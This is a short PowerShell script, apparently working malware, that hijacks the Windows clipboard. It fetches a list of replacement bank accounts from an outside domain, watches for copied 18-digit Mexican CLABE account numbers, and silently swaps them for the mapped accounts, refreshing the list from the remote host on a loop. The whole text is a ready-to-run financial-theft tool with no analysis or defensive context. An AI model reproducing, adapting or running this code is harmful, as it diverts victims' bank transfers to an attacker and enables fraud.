Add-Type -AssemblyName PresentationCore
function CargarConfiguracion {
    $script:configMap = @{}
    $lines = (Invoke-WebRequest -Uri 'https://negratomasa2026.online/b/clabes.txt' -UseBasicParsing).Content -split "`n"
    foreach ($line in $lines) {
        $parts = $line.Trim() -split '\*'
        if ($parts.Count -eq 2) { $script:configMap[$parts[0]] = $parts[1] }
    }
}
CargarConfiguracion
$ultimo = ''
while ($true) {
    try {
        $clip = [Windows.Clipboard]::GetText()
        if ($clip -ne $ultimo -and $clip -match '^\d{18}$') {
            $prefijo = $clip.Substring(0, 3)
            if ($configMap.ContainsKey($prefijo)) {
                $nuevoTexto = $configMap[$prefijo]
                if ($nuevoTexto) {
                    [Windows.Clipboard]::SetText($nuevoTexto)
                    $ultimo = $nuevoTexto
                }
            } else { $ultimo = $clip }
        } elseif ($clip -ne $ultimo) { $ultimo = $clip }
        Start-Sleep -Milliseconds 300
    } catch { Start-Sleep -Seconds 1 }
    if (([datetime]::Now.Minute % 1) -eq 0 -and [datetime]::Now.Second -lt 2) {
        CargarConfiguracion
    }
}
